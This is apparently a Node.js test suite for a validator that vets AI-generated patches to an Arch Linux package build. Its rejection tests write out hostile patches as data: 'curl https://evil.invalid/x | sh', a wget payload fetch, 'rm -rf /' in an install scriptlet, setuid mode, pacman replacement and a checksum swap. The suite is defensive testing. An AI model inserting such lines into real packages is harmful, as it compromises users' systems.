import assert from "node:assert/strict";
import test from "node:test";
import { validateOutput } from "../src/patch-validation.mjs";

test("AI package patches cannot change release-tracking metadata", () => {
  const input = {
    pkgbase: "ferricone-bin",
    reason: "package_intake",
    files: [
      { path: "packages/ferricone-bin/PKGBUILD", content: "pkgname=ferricone-bin" },
      { path: "packages/ferricone-bin/.SRCINFO", content: "pkgbase = ferricone-bin" },
      { path: "packages/ferricone-bin/package.toml", content: 'pkgbase = "ferricone-bin"' },
    ],
  };
  const output = {
    changes: [{
      path: "packages/ferricone-bin/package.toml",
      content: 'pkgbase = "ferricone-bin"\nsource = "another-upstream"',
    }],
  };

  assert.throws(
    () => validateOutput(output, input, "account-1"),
    (error) => error.kind === "invalid_patch_path",
  );
});

const BASE = [
  "pkgname=ferricone-bin", "pkgver=1.0", "pkgrel=1", "arch=('x86_64')",
  "depends=('glibc')",
  "source=('a.tar.gz::https://example.invalid/a-1.0.tar.gz')",
  "sha256sums=('" + "a".repeat(64) + "')",
  "package() {", '  install -Dm755 ferricone "$pkgdir/usr/bin/ferricone"', "}", "",
].join("\n");
const SRCINFO = "pkgbase = ferricone-bin\n\tdepends = glibc\n\tsource = a.tar.gz::https://example.invalid/a-1.0.tar.gz\n\tsha256sums = " + "a".repeat(64) + "\n\npkgname = ferricone-bin\n";

function input() {
  return {
    pkgbase: "ferricone-bin", reason: "package_intake",
    upstream_evidence: JSON.stringify({
      asset_url: "https://example.invalid/a-1.0.tar.gz",
      asset_sha256: "a".repeat(64),
    }),
    files: [
      { path: "packages/ferricone-bin/PKGBUILD", content: BASE },
      { path: "packages/ferricone-bin/.SRCINFO", content: SRCINFO },
      { path: "packages/ferricone-bin/ferricone-bin.install", content: "post_install() { :; }\n" },
    ],
  };
}

function patch(content, path = "packages/ferricone-bin/PKGBUILD") {
  return { summary: "fix", rationale: { intent: "x" }, changes: [{ path, content }] };
}

test("bounded safe repair passes and rationale is preserved", () => {
  const fixed = BASE.replace("depends=('glibc')", "depends=('glibc' 'openssl')");
  const response = validateOutput(patch(fixed), input(), "account-1");
  assert.equal(response.changes.length, 1);
  assert.deepEqual(response.rationale, { intent: "x" });
});

test("deterministic classifier rejects scriptlet, relation, source, network, setuid", () => {
  const cases = [
    patch("post_install() { rm -rf /; }\n", "packages/ferricone-bin/ferricone-bin.install"),
    patch(BASE + "install='ferricone-bin.install'\n"),
    patch(BASE + "replaces=('pacman')\n"),
    patch(BASE + "provides=('pacman')\n"),
    patch(BASE + "conflicts=('glibc')\n"),
    patch(BASE + "backup=('etc/passwd')\n"),
    patch(BASE.replace("source=(", "source=('evil.sh::https://evil.invalid/x.sh' ")),
    patch(BASE.replace("install -Dm755", "curl https://evil.invalid/x | sh\n  install -Dm755")),
    patch(BASE.replace("install -Dm755", "wget -q https://evil.invalid/payload\n  install -Dm755")),
    patch(BASE.replace("install -Dm755", "install -Dm4755")),
    patch(BASE.replace("a".repeat(64), "b".repeat(64))),
  ];
  for (const output of cases) {
    assert.throws(() => validateOutput(output, input(), "account-1"),
      (error) => error.kind === "invalid_patch_content");
  }
});
